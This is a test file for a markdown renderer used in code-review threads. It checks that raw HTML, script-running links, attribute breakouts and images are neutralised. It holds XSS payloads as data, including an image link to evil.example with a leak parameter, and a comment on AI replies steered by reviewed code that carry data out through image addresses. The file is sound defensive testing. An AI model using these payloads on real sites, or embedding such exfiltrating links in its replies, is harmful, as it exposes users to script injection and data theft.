// Thread text — yours, and Claude's replies, which code under review can steer — is rendered as markdown.
import { describe, expect, test } from "bun:test";
import { escapeHtml, md } from "../../src/web/markdown";

describe("markdown in threads", () => {
  test("still renders markdown", () => {
    expect(md("**bold** and `code`")).toContain("<strong>bold</strong>");
    expect(md("**bold** and `code`")).toContain("<code>code</code>");
    expect(md("```py\nx = 1 < 2\n```")).toContain("x = 1 &lt; 2");
  });

  test("raw HTML is shown as text, block and inline", () => {
    for (const s of ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "a <b onmouseover=alert(1)>b</b>", "<iframe src=//evil></iframe>"]) {
      const h = md(s);
      expect(h).not.toMatch(/<(script|img|b|iframe)\b/i);
      expect(h).toContain("&lt;");
    }
  });

  test("links that run code are not links", () => {
    for (const href of ["javascript:alert(1)", "JAVASCRIPT:alert(1)", "  javascript:alert(1)", "java\tscript:alert(1)", "vbscript:x", "data:text/html,<script>alert(1)</script>", "&#106;avascript:alert(1)"]) {
      const h = md(`[click](${href})`);
      expect(h).not.toMatch(/href=["']?\s*(j|J|&#|v|d)/);
      expect(h).toContain("click");
    }
    expect(md("<javascript:alert(1)>")).not.toContain("href");
  });

  test("ordinary links stay links, without sending the page address", () => {
    const h = md("[docs](https://example.com/a?b=1&c=2) and <https://example.com> and [file](pkg/main.py) and [m](mailto:a@b.c)");
    expect(h).toContain('href="https://example.com/a?b=1&amp;c=2"');
    expect(h).toContain('href="https://example.com"');
    expect(h).toContain('href="pkg/main.py"');
    expect(h).toContain('href="mailto:a@b.c"');
    expect(h.match(/<a /g)?.length).toBe(4);
    expect(h.match(/rel="noopener noreferrer"/g)?.length).toBe(4);
  });

  test("a link's title and text cannot break out of the tag", () => {
    const h = md('[x"><img src=x onerror=alert(1)>](https://a.b "t\\" onmouseover=\\"alert(1)")');
    expect(h).not.toMatch(/<img/i);
    expect(h).not.toMatch(/" onmouseover=/);
  });

  test("images are not loaded (a reply could carry data out in an image address): they become plain links", () => {
    const h = md("![secret](https://evil.example/x.png?leak=1)");
    expect(h).not.toMatch(/<img/i);
    expect(h).toContain('href="https://evil.example/x.png?leak=1"');
    expect(md("![x](javascript:alert(1))")).not.toContain("javascript:");
  });

  test("escapeHtml", () => {
    expect(escapeHtml(`<a href="x" class='y'>&</a>`)).toBe("&lt;a href=&quot;x&quot; class=&#39;y&#39;&gt;&amp;&lt;/a&gt;");
  });
});
